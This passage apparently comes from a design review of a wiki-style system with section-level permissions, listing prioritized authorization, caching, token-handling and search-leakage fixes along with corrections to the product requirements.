| 1 | AD-10 checks the containing **Section**, not the Article; presigned TTL is a number; URLs are minted per request and never stored in content | Critical |
| 2 | AD-7 states the composition contract (conjunctive, `WHERE` or required `INNER JOIN`, never `LEFT JOIN ON`/`OR`/`NOT`/projection) **and** exports a section-visibility predicate alongside the article one; move both to `common/authz/` | Critical |
| 3 | A DB check constraint flooring `section.level >= article.level`; define "effective permission level"; AD-17's filter expressed against the effective level | Critical |
| 4 | AD-6/AD-14/AD-15 choose: section-scoped patching, or articles with redacted sections are editable only at or above the highest section level | Critical |
| 5 | No ordinal, sort key, or position-derived anchor crosses the API; every derived structural value (TOC threshold, section count, word count) computed over the visible set | Critical |
| 6 | A client-security AD: token storage, sanitization of member-authored rich text, strict CSP with `img-src`/`connect-src`, store cleared on sign-out and never persisted | Critical |
| 7 | Flags and Suggested Changes carry the effective level of the Section they anchor to | High |
| 8 | Notifications store references and are composed at read time; state how "who holds `Edit` here" is answered without a grant mirror, or accept the mirror explicitly with its staleness bound | High |
| 9 | AD-15 states what a snapshot carries (level included), section identity across revisions, and which level filters a cross-reclassification diff — failing closed on an unresolvable level | High |
| 10 | Revision list, last-edited, and any per-actor ETag computed from the visible projection | High |
| 11 | AD-6's conflict precondition evaluated over the actor's visible section set; reconcile view is a filtered projection | High |
| 12 | Reconcile the two diagrams; state the CloudFront behaviour split, the API cache policy, `index.html` no-cache, and CORS | High |
| 13 | Fail-closed claim handling (missing/malformed → `None`, local FR-6 clamping, `iss`/`aud`/namespace validation); AD-18 startup assertion and non-env-var issuer pinning | High |
| 14 | An AD for FR-30 sampling; search totals as `COUNT(DISTINCT article_id)` before `LIMIT`; rank over visible sections; state timing as out of the threat model | Medium-High |
| 15 | An `audit/` module with an owner; section-classification rules; transaction boundaries; idempotency key on save | Medium |

## Upstream corrections this pass implies

1. **FR-16's "media inherits the access rules of its containing Article"** is the wrong unit after AD-14. It should read *containing Section*.
2. **FR-33's ≥3-heading TOC threshold** needs a sentence saying the count is over sections the reader receives.
3. **FR-9's "editing and Revision history remain article-level boundaries"** is now false in both directions — AD-14/AD-15 make history section-filtered, and N4 forces editing to become section-aware. The Out of Scope note under FR-9 should be rewritten rather than left contradicting the architecture.
4. **PRD §5's timing-indistinguishability NFR and FR-30's version of it** are not met by anything in the spine and should either get a mechanism or be scoped down honestly.
5. **PRD Open Question 6 (audit readability)** still blocks schema work, and now so does a new one: **may a Section carry a level below its Article's, and may a Member set a Section above their own ceiling?**
